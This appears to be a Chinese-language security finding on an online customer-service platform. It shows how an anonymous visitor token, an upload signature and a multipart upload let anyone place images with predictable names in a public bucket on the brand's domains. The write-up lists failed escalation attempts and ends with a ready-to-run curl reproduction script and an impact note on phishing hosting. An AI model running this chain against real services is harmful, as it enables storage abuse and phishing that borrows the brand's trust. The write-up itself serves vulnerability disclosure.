# OCS 在线客服中台：匿名访客上传链（取签 → 上传 → 公共桶匿名读）

## 0. 前提与角色
- 访客端 API 根：`https://<HOST>:<PORT>/api/v1/v/*`（init / oss/sign）
- 上传端点：`https://<UL>/api/v1/f/wj/tr`，`<UL>` 由取签响应 `data.ul` 下发（S3 兼容对象存储）
- 凭据：**无**。任一匿名访客 token 即可（`POST /api/v1/v/init`）
- `cid`：租户 id（`data.cp.id`，数字），与页面 URL 里的公开 key 不是同一个值

## 1. 匿名 init 拿访客 token
```
POST https://<HOST>:<PORT>/api/v1/v/init HTTP/1.1
Content-Type: application/json

{"cid":"<页面 URL 的公开 key>","vid":""}
```
响应取 `data.tk`（访客 token）与 `data.cp.id`（租户数字 id）。

## 2. 取上传签名与上传主机
```
GET /api/v1/v/oss/sign?cid=<CP_ID> HTTP/1.1
Host: <HOST>:<PORT>
x-v-token: <TK>
Origin: <客服控制台 origin>
```
```
HTTP/1.1 200
{"code":200,"data":{
  "cid":"<CP_ID>",
  "dir":"s-chat",
  "et":"<epoch 毫秒，有效期>",
  "og":1,
  "sn":"<签名>",
  "ul":"<上传主机>",
  "ulw":["<品牌通配域1>","<品牌通配域2>"]
},"msg":"操作成功"}
```
判据：`code=200` 且 `sn/et/ul/ulw` 齐全。缺 `x-v-token` → `{"code":401,"msg":"未登录或token已经过期"}`。

## 3. 上传（客户端真实契约）
```
POST /api/v1/f/wj/tr HTTP/1.1
Host: <ul>
sign: <sn>
expTime: <et>
If-None-Match: *
Content-Type: multipart/form-data; boundary=...

file=@probe.png (image/png, 70B)
cid=<CP_ID>
dir=s-chat
og=1
fg=0
fn=<可控文件名>.png
```
```
HTTP/1.1 200
{"code":200,"message":"操作成功","data":{"url":"/s-chat/ichat/20261106/<可控文件名>.png","name":"probe.png"}}
```

契约硬点（全部踩过）：
- `sign` / `expTime` 请求头必须与取签返回的 `sn` / `et` 逐字一致；
- multipart 的 `og` 必须是整数 `1`、`fg` 必须是 `0`；缺省或空串 → `500 For input string: ""`，**很容易误判成通道不可用**；
- `cid` 必须与取签时的 `cid` 一致，否则 `{"code":30003,"message":"签名失败"}`；
- `dir` 只能是约定值（`s-chat`），改为 `conf` 等 → `{"code":500,"message":"操作失败"}`；
- `fn` 可客户端控制（路径可预测），但含 `../` → `{"code":500,"message":"操作失败"}`。

## 4. 匿名回读（公共托管判定）
```
GET https://<ul>/s-chat/ichat/<yyyymmdd>/<fn> HTTP/1.1
Host: <ul>
（零 Cookie、零 token）
```
```
HTTP/1.1 200
Content-Type: image/png
Content-Length: 70
X-Content-Type-Options: nosniff
X-Amz-Request-Id: <id>
```
判据：
1. 匿名 200，响应体 SHA1 与上传原件一致；
2. 同一对象在取签返回的 `ulw` 品牌通配域上同样 200（说明多个品牌根域共用一个公共桶）；
3. 有 `X-Amz-Request-Id` → 底层为 S3 兼容对象存储。

## 5. 边界（已实测证否的升级路径）
| 尝试 | 结果 | 含义 |
|---|---|---|
| `fn=*.txt` / `*.html` / `*.svg` | `{"code":30001,"message":"文件黑名单"}` | 活动内容上传被扩展名黑名单挡住 |
| 跨租户 cid（用 A 的 sign 配 B 的 cid） | `{"code":30003,"message":"签名失败"}` | 租户与签名绑定 |
| `dir=conf` | `{"code":500,"message":"操作失败"}` | 目录受限 |
| `fn=../../../conf/<cid>/x.png` | `{"code":500,"message":"操作失败"}` | 路径穿越被校验拦截 |
| 不带 `x-v-token` 取签 | `{"code":401,...}` | 取签仍需访客身份（但匿名可得） |

结论：拿到了"往运营方品牌域公共桶无限投放图片"的能力，**未**拿到写 `/conf/<cid>`、跨租户、或可执行活动内容的路径；响应带 `nosniff`，图片位不可当 XSS 用。

## 6. 一键复现（bash + jq）
```bash
BASE=https://<HOST>:<PORT>
TK=$(curl -sk --noproxy '*' -X POST "$BASE/api/v1/v/init" \
      -H 'Content-Type: application/json' \
      -d '{"cid":"<PUBLIC_KEY>","vid":""}' | jq -r '.data.tk')
CP=$(curl -sk --noproxy '*' -X POST "$BASE/api/v1/v/init" \
      -H 'Content-Type: application/json' \
      -d '{"cid":"<PUBLIC_KEY>","vid":""}' | jq -r '.data.cp.id')
R=$(curl -sk --noproxy '*' "$BASE/api/v1/v/oss/sign?cid=$CP" -H "x-v-token: $TK")
SN=$(echo "$R" | jq -r .data.sn); ET=$(echo "$R" | jq -r .data.et); UL=$(echo "$R" | jq -r .data.ul)
curl -sk --noproxy '*' -X POST "https://$UL/api/v1/f/wj/tr" \
  -H "sign: $SN" -H "expTime: $ET" -H 'If-None-Match: *' \
  -F 'file=@probe.png;type=image/png' -F "cid=$CP" -F 'dir=s-chat' \
  -F 'og=1' -F 'fg=0' -F 'fn=probe.png'
curl -sk --noproxy '*' -D - "https://$UL/s-chat/ichat/$(date +%Y%m%d)/probe.png" -o /dev/null
```
（init 只需调一次，`tk` 与 `cp.id` 从同一响应取即可。）

## 7. 影响面
- 无账号可向运营方品牌域名的公共桶持续投放任意图片，路径/文件名可控可预测 → 钓鱼素材托管、仿冒资源承载、存储滥用；
- 对象与品牌域同源挂载，社工场景下可信度更高；
- 不可执行脚本（黑名单 + nosniff），不构成直接 XSS/RCE。